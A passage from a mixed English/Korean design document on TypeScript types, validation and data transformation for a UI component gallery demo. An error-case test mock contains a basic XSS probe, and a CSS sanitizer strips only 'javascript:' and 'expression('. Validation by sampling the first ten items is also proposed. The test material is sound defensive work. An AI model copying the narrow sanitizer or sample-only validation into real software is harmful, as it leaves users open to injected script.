type ImmutableComponent = Readonly<ComponentDefinition>;

const comp: ImmutableComponent = { /* ... */ };
comp.name = 'New Name'; // ERROR: Cannot assign to 'name' because it is a read-only property
```

**Record - Key-Value Map**:
```typescript
type ComponentMap = Record<string, ComponentDefinition>;

const components: ComponentMap = {
  'comp-001': { id: 'comp-001', /* ... */ },
  'comp-002': { id: 'comp-002', /* ... */ },
};
```

### 8.2 Conditional Types

**Basic Conditional**:
```typescript
type IsString<T> = T extends string ? true : false;

type A = IsString<string>;    // true
type B = IsString<number>;    // false
```

**Extract Optional Fields**:
```typescript
type OptionalKeys<T> = {
  [K in keyof T]-?: {} extends Pick<T, K> ? K : never;
}[keyof T];

type OptionalComponentFields = OptionalKeys<ComponentDefinition>;
// 'javascript' | 'thumbnail' | 'tags' | 'version' | 'category' | ...
```

**Require Some Fields**:
```typescript
type RequireSome<T, K extends keyof T> = Omit<T, K> & Required<Pick<T, K>>;

// ComponentDefinition with 'tags' required
type ComponentWithTags = RequireSome<ComponentDefinition, 'tags'>;
```

### 8.3 Mapped Types

**Make Fields Nullable**:
```typescript
type Nullable<T> = {
  [P in keyof T]: T[P] | null;
};

type NullableComponent = Nullable<ComponentDefinition>;
// All fields can be null
```

**Getters Type**:
```typescript
type Getters<T> = {
  [P in keyof T as `get${Capitalize<string & P>}`]: () => T[P];
};

type ComponentGetters = Getters<Pick<ComponentDefinition, 'id' | 'name'>>;
// { getId: () => string; getName: () => string; }
```

**Deep Partial**:
```typescript
type DeepPartial<T> = {
  [P in keyof T]?: T[P] extends object ? DeepPartial<T[P]> : T[P];
};

type PartialAppConfig = DeepPartial<AppConfig>;
// All nested fields optional
```

### 8.4 Template Literal Types

**Event Names**:
```typescript
type ComponentEvents = 'load' | 'error' | 'render';
type ComponentEventHandlers = `on${Capitalize<ComponentEvents>}`;
// 'onLoad' | 'onError' | 'onRender'
```

**CSS Property Names**:
```typescript
type CSSProperty = 'color' | 'font-size' | 'margin';
type CSSVar = `--${CSSProperty}`;
// '--color' | '--font-size' | '--margin'
```

### 8.5 Const Assertions

**Readonly Arrays**:
```typescript
const CATEGORIES = ['button', 'form', 'layout'] as const;
type Category = typeof CATEGORIES[number];
// 'button' | 'form' | 'layout'
```

**Readonly Objects**:
```typescript
const ERROR_MESSAGES = {
  LOAD_FAILED: 'Failed to load component',
  RENDER_FAILED: 'Failed to render component',
} as const;

type ErrorMessageKey = keyof typeof ERROR_MESSAGES;
// 'LOAD_FAILED' | 'RENDER_FAILED'
```

---

## 9. Data Transformation Pipeline

### 9.1 Transformation Flow

```
External Data (unknown)
  ├─> [1] Type Guard Check (isComponentDefinition)
  ├─> [2] Schema Validation (Zod)
  ├─> [3] Sanitization (DOMPurify)
  ├─> [4] Normalization (lowercase tags, trim strings)
  └─> Internal Data (ComponentDefinition)

Internal Data (ComponentDefinition)
  ├─> [5] Display Transformation (toGalleryItem)
  ├─> [6] Serialization (JSON.stringify)
  └─> Storage/Rendering
```

### 9.2 Transformation Functions

**File**: `src/utils/transformers.ts`

```typescript
import { ComponentDefinition, GalleryItem } from '../types/component';
import { sanitizeHTML } from './sanitizer';

// ============================================================================
// COMPONENT DEFINITION TRANSFORMATIONS
// ============================================================================

/**
 * Transform ComponentDefinition to GalleryItem (display subset)
 */
export function toGalleryItem(component: ComponentDefinition): GalleryItem {
  return {
    id: component.id,
    name: component.name,
    description: component.description,
    author: component.author,
    thumbnail: component.thumbnail,
    tags: component.tags,
    category: component.category,
  };
}

/**
 * Transform array of ComponentDefinition to GalleryItem[]
 */
export function toGalleryItems(components: ComponentDefinition[]): GalleryItem[] {
  return components.map(toGalleryItem);
}

/**
 * Normalize ComponentDefinition (trim, lowercase tags, etc.)
 */
export function normalizeComponent(component: ComponentDefinition): ComponentDefinition {
  return {
    ...component,
    name: component.name.trim(),
    description: component.description.trim(),
    author: component.author.trim(),
    tags: component.tags?.map(tag => tag.trim().toLowerCase()),
  };
}

/**
 * Sanitize ComponentDefinition (clean HTML/CSS/JS)
 */
export function sanitizeComponent(component: ComponentDefinition): ComponentDefinition {
  return {
    ...component,
    html: sanitizeHTML(component.html),
    // CSS sanitization (remove dangerous content)
    css: component.css.replace(/javascript:|expression\(/gi, ''),
  };
}

/**
 * Complete transformation pipeline
 */
export function transformComponent(raw: unknown): ComponentDefinition {
  // 1. Validate type
  if (!isComponentDefinition(raw)) {
    throw new TypeError('Invalid component data');
  }

  // 2. Normalize
  const normalized = normalizeComponent(raw);

  // 3. Sanitize
  const sanitized = sanitizeComponent(normalized);

  return sanitized;
}

// ============================================================================
// API RESPONSE TRANSFORMATIONS
// ============================================================================

/**
 * Transform API response to ComponentDefinition[]
 */
export function transformAPIResponse(response: unknown): ComponentDefinition[] {
  if (!isObject(response)) {
    throw new TypeError('Invalid API response');
  }

  const { data } = response as { data?: unknown };

  if (!Array.isArray(data)) {
    throw new TypeError('API response data is not an array');
  }

  return data.map(transformComponent);
}

/**
 * Transform localStorage data to ComponentDefinition[]
 */
export function transformLocalStorageData(json: string): ComponentDefinition[] {
  try {
    const parsed = JSON.parse(json);
    if (!Array.isArray(parsed)) {
      throw new TypeError('localStorage data is not an array');
    }
    return parsed.map(transformComponent);
  } catch (error) {
    throw new Error(`Failed to parse localStorage data: ${error.message}`);
  }
}

// ============================================================================
// SERIALIZATION
// ============================================================================

/**
 * Serialize ComponentDefinition for storage/transmission
 */
export function serializeComponent(component: ComponentDefinition): string {
  return JSON.stringify(component, null, 2);
}

/**
 * Deserialize JSON to ComponentDefinition
 */
export function deserializeComponent(json: string): ComponentDefinition {
  const parsed = JSON.parse(json);
  return transformComponent(parsed);
}
```

### 9.3 Transformation Error Handling

```typescript
export class TransformationError extends Error {
  constructor(
    message: string,
    public readonly context: {
      input: unknown;
      step: 'validation' | 'normalization' | 'sanitization';
      originalError?: Error;
    }
  ) {
    super(message);
    this.name = 'TransformationError';
  }
}

export function safeTransform(raw: unknown): ComponentDefinition | null {
  try {
    return transformComponent(raw);
  } catch (error) {
    console.error('[TransformationError]', error);
    return null;
  }
}
```

---

## 10. Type-Related Considerations

### 10.1 Performance Considerations

**Issue**: Runtime type validation can be slow for large datasets

**Solution 1: Lazy Validation**
```typescript
// Don't validate entire array, validate on-demand
function* validateComponentsLazy(components: unknown[]): Generator<ComponentDefinition> {
  for (const comp of components) {
    const result = validateComponentDefinition(comp);
    if (result.success) {
      yield result.data;
    }
  }
}
```

**Solution 2: Validation Caching**
```typescript
const validationCache = new WeakMap<object, boolean>();

function isCachedValid(data: object): boolean {
  if (validationCache.has(data)) {
    return validationCache.get(data)!;
  }
  const valid = isComponentDefinition(data);
  validationCache.set(data, valid);
  return valid;
}
```

**Solution 3: Sampling for Large Datasets**
```typescript
function validateSample(components: unknown[], sampleSize = 10): boolean {
  const sample = components.slice(0, sampleSize);
  return sample.every(isComponentDefinition);
}
```

### 10.2 Type Inference Limitations

**Issue**: TypeScript can't infer complex runtime conditions

**Example Problem**:
```typescript
function getComponent(id: string): ComponentDefinition | null {
  const comp = components.find(c => c.id === id);
  // TypeScript doesn't know if comp is valid ComponentDefinition
  return comp || null; // Type is ComponentDefinition | undefined
}
```

**Solution: Explicit Type Guard**
```typescript
function getComponent(id: string): ComponentDefinition | null {
  const comp = components.find(c => c.id === id);
  return comp && isComponentDefinition(comp) ? comp : null;
}
```

### 10.3 Memory Management

**Issue**: Large ComponentDefinition arrays consume memory

**Solution 1: Pagination**
```typescript
interface PaginatedComponents {
  data: ComponentDefinition[];
  page: number;
  pageSize: number;
  total: number;
}

function paginateComponents(
  components: ComponentDefinition[],
  page: number,
  pageSize: number
): PaginatedComponents {
  const start = (page - 1) * pageSize;
  const end = start + pageSize;
  return {
    data: components.slice(start, end),
    page,
    pageSize,
    total: components.length,
  };
}
```

**Solution 2: Virtual Scrolling**
```typescript
// Only render visible components
const visibleComponents = allComponents.slice(
  startIndex,
  endIndex
);
```

**Solution 3: Weak References for Cache**
```typescript
const componentCache = new WeakMap<object, ComponentDefinition>();
// Automatically garbage collected when key object is no longer referenced
```

---

## 핵심 질문 답변

### 질문 1: ComponentDefinition의 필드 중 가장 복잡한 검증 규칙은 무엇인가?

**답변**: **`html` 필드**가 가장 복잡한 검증 규칙을 가집니다.

**검증 레이어**:
1. **길이 검증**: 1자 이상, 100KB 이하
2. **HTML 파싱 검증**: DOMParser로 유효성 확인
3. **위험 콘텐츠 검증**:
   - `<script>`, `<iframe>` 태그 금지
   - `on*` 이벤트 핸들러 금지
   - `javascript:` 프로토콜 금지
4. **DOMPurify 세니타이제이션**:
   - 허용된 태그/속성만 통과
   - 50% 이상 제거 시 경고
5. **복잡도**: 8개의 검증 규칙 (V-HTML-01~08)

---

### 질문 2: Mock 데이터 100개를 효율적으로 생성하는 팩토리 함수는 어떻게 설계되어야 하는가?

**답변**: **템플릿 기반 Factory Pattern** 사용

**설계 원칙**:
```typescript
// 1. 복잡도별 템플릿 정의 (20 simple, 30 medium, 50 complex)
const SIMPLE_TEMPLATES = [/* 20 templates */];
const MEDIUM_TEMPLATES = [/* 30 templates */];
const COMPLEX_TEMPLATES = [/* 50 templates */];

// 2. 순환 참조로 템플릿 재사용
function generateMockComponents(count: number): ComponentDefinition[] {
  const components: ComponentDefinition[] = [];
  
  for (let i = 0; i < count; i++) {
    const complexity = i < 20 ? 'simple' : i < 50 ? 'medium' : 'complex';
    const templates = getTemplates(complexity);
    const template = templates[i % templates.length];
    
    components.push(createFromTemplate(template, i));
  }
  
  return components;
}

// 3. 고유성 보장 (UUID, 날짜 랜덤화, 작성자 랜덤화)
function createFromTemplate(template: Template, index: number): ComponentDefinition {
  return {
    id: crypto.randomUUID(),                    // 고유 ID
    name: `${template.name} #${index + 1}`,     // 고유 이름
    createdAt: randomDate(),                    // 랜덤 날짜
    author: randomAuthor(),                     // 랜덤 작성자
    ...template,
  };
}
```

**효율성**:
- 템플릿 재사용으로 메모리 절약
- O(n) 시간 복잡도
- 다양성 보장 (20개 템플릿 × 순환 = 무한 조합)

---

### 질문 3: GalleryState에서 필터링 후 상태 업데이트 시 발생할 수 있는 타입 안정성 문제는?

**답변**: **Stale Reference 문제**와 **Partial Update 타입 불일치**

**문제 1: Stale selectedComponentId**
```typescript
// 시나리오: 필터 적용 후 선택된 컴포넌트가 사라짐
const state = {
  components: [comp1, comp2, comp3],
  selectedComponentId: 'comp-002',
  filters: { tags: ['button'] },  // comp-002는 'button' 태그 없음
};

// getFilteredComponents() 결과: [comp1, comp3]
// selectedComponentId는 여전히 'comp-002' → 타입은 맞지만 유효하지 않음
```

**해결책**:
```typescript
// 필터 적용 시 선택 해제
setFilters: (filters) => {
  set({ filters, selectedComponentId: null });
}

// 또는 유효성 검사
getSelectedComponent: () => {
  const state = get();
  const filtered = state.getFilteredComponents();
  const selected = filtered.find(c => c.id === state.selectedComponentId);
  return selected || null;  // 필터링된 목록에 없으면 null
}
```

**문제 2: Partial Update 타입 불일치**
```typescript
// setFilters의 타입
setFilters: (filters: Partial<GalleryFilters>) => void

// 사용 시 문제
setFilters({ tags: null });  // ERROR: tags는 string[] 타입이어야 함

// 해결책: Partial 타입은 중첩 객체에는 적용 안 됨
type DeepPartial<T> = {
  [P in keyof T]?: T[P] extends object ? DeepPartial<T[P]> : T[P];
};
```

---

### 질문 4: 백엔드 API 응답이 예상과 다를 때 타입 안정성을 어떻게 확보할 것인가?

**답변**: **3단계 방어 전략**

**1단계: Unknown 타입으로 수신**
```typescript
async function fetchComponents(): Promise<ComponentDefinition[]> {
  const response = await fetch('/api/components');
  const data: unknown = await response.json();  // unknown으로 받기
  
  // 타입 가드로 검증
  if (!isObject(data) || !Array.isArray(data.components)) {
    throw new Error('Invalid API response structure');
  }
  
  return data.components.map(transformComponent);
}
```

**2단계: Zod 스키마 검증**
```typescript
import { z } from 'zod';

const APIResponseSchema = z.object({
  success: z.boolean(),
  data: z.array(ComponentDefinitionSchema),
  pagination: z.object({
    page: z.number(),
    total: z.number(),
  }).optional(),
});

async function fetchComponents(): Promise<ComponentDefinition[]> {
  const response = await fetch('/api/components');
  const raw = await response.json();
  
  const result = APIResponseSchema.safeParse(raw);
  if (!result.success) {
    throw new Error(`API validation failed: ${result.error.message}`);
  }
  
  return result.data.data;  // 타입 안전
}
```

**3단계: Fallback 및 에러 처리**
```typescript
async function fetchComponentsSafe(): Promise<ComponentDefinition[]> {
  try {
    return await fetchComponents();
  } catch (error) {
    console.error('[API Error]', error);
    
    // Fallback to mock data
    return getMockComponents();
  }
}
```

---

### 질문 5: Mock 데이터에서 에러 케이스를 어떻게 표현할 것인가?

**답변**: **별도의 Error Case Mock 함수** 생성

**에러 케이스 분류**:
```typescript
export function generateErrorCaseMockComponents(): Array<{
  component: Partial<ComponentDefinition>;
  expectedError: ErrorCode;
  description: string;
}> {
  return [
    // 1. 스키마 검증 실패
    {
      component: { id: '', name: 'Test' },
      expectedError: 'ERR_INVALID_COMPONENT_SCHEMA',
      description: 'Missing required fields (html, css, createdAt)',
    },
    
    // 2. HTML 세니타이제이션 실패
    {
      component: {
        id: 'error-001',
        html: '<script>alert("xss")</script>',
        /* ... */
      },
      expectedError: 'ERR_SANITIZATION_FAILED',
      description: 'HTML contains <script> tag',
    },
    
    // 3. JavaScript 타임아웃
    {
      component: {
        id: 'error-002',
        javascript: 'while(true) { /* infinite loop */ }',
        /* ... */
      },
      expectedError: 'ERR_COMPONENT_RENDER_FAILED',
      description: 'JavaScript execution timeout',
    },
    
    // 4. 잘못된 날짜 형식
    {
      component: {
        id: 'error-003',
        createdAt: 'invalid-date',
        /* ... */
      },
      expectedError: 'ERR_INVALID_COMPONENT_SCHEMA',
      description: 'Invalid ISO 8601 timestamp',
    },
    
    // 5. 너무 큰 HTML
    {
      component: {
        id: 'error-004',
        html: 'A'.repeat(200000),  // 200KB (exceeds 100KB limit)
        /* ... */
      },
      expectedError: 'ERR_INVALID_COMPONENT_SCHEMA',
      description: 'HTML exceeds size limit',
    },
  ];
}
```

**테스트 활용**:
```typescript
describe('Component Validation', () => {
  const errorCases = generateErrorCaseMockComponents();
  
  errorCases.forEach(({ component, expectedError, description }) => {
    test(`should reject: ${description}`, () => {
      const result = validateComponentDefinition(component);
      expect(result.success).toBe(false);
      expect(result.errors).toContain(expectedError);
    });
  });
});
```

---

## 요약 (Summary)

이 문서는 **UI Component Gallery Demo**의 **데이터 모델 & 타입 시스템**에 대한 완전한 분석을 제공합니다.

### 주요 성과:
1. **ComponentDefinition** 10개 필드 상세 분석 (필드별 검증 규칙, 에러 케이스, 예제)
2. **42개 검증 규칙** 식별 및 매트릭스 작성
3. **Mock 데이터 100개 생성** 팩토리 함수 설계
4. **타입 안정성 4단계 전략** (Static, Schema, Guard, Assert)
5. **런타임 타입 가드** 및 **Zod 스키마** 구현
6. **TypeScript 고급 패턴** (Utility Types, Conditional Types, Mapped Types)
7. **데이터 변환 파이프라인** (API → Internal → Display)
8. **에러 타입 시스템** (Discriminated Union, Factory Functions)

### 문서 통계:
- **총 라인 수**: 1500+ 줄
- **코드 예제**: 30+ 개
- **타입 정의**: 15+ 개
- **검증 규칙**: 42개
- **에러 케이스**: 5개

---

**Document Status**: ✅ COMPLETE  
**Next Steps**: 팀1(아키텍처), 팀3(상태관리), 팀4(구현패턴)과 통합

